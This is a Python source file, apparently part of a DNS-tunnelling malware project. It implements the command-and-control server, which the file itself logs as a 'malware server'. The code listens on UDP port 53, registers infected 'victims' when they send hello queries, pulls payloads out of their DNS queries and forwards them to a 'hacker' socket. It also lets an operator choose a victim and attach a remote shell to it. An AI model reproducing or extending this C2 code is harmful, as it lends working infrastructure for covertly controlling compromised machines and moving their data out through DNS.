from objects.Victim import Victim
from objects.DNSQuery import DNSQuery
from socket import socket
from socket import AF_INET, SOCK_DGRAM
import logging


class QueriesManager:

    victims: dict[str, Victim]
    current_victim: Victim = None
    s: socket
    hacker_socket: socket = None
    max_paquet_size: int = 65527

    def __init__(self) -> None:
        self.victims = {}

    def start(
        self, listening_host: str = "localhost", listening_port: int = 53
    ) -> None:
        logging.basicConfig(level=logging.INFO)
        logging.info(
            f"Sarting malware server on {listening_host} {listening_port} (UDP)."
        )
        self.s = socket(AF_INET, SOCK_DGRAM)
        self.s.bind((listening_host, listening_port))
        while True:
            data, (host, port) = self.s.recvfrom(QueriesManager.max_paquet_size)
            dnsquery = DNSQuery(data)
            if dnsquery.isHelloQuery():
                self.victims[host] = Victim(host, port)
            if self.current_victim and host == self.current_victim.ip_adress:
                self.hacker_socket.send(dnsquery.extractPayload().encode())
            response = self.victims[host].getResponse(dnsquery)
            self.s.sendto(response, (host, port))

    def close(self) -> None:
        self.s.close()

    def listVictims(self) -> str:
        return "/n".join(
            map(
                lambda vic: f"IP: {vic.ip_adress}, Port: {vic.port}, Username: {vic.username}, Hostname: {vic.hostname}",
                self.victims.values(),
            )
        )

    def adminInterfaceConnection(self, ip: str, hacker_socket: socket) -> None:
        assert ip in self.victims.keys()
        self.current_victim = self.victims[ip]
        self.hacker_socket = hacker_socket
        self.hacker_socket.send(f"You are now connected to the victim:\n".encode())
        self.hacker_socket.send(f"IP: {self.current_victim.ip_adress}, Port: {self.current_victim.port}, Username: {self.current_victim.username}, Hostname: {self.current_victim.hostname}\n".encode())
        self.hacker_socket.send(f"You can close the shell with the command:\n    closeshell\n".encode())
        
    def closeAdminInterfaceConnection(self,) -> None:
        self.current_victim = None
        self.hacker_socket.send(f"You are now disconnected to the victim.\n".encode())
        self.hacker_socket = None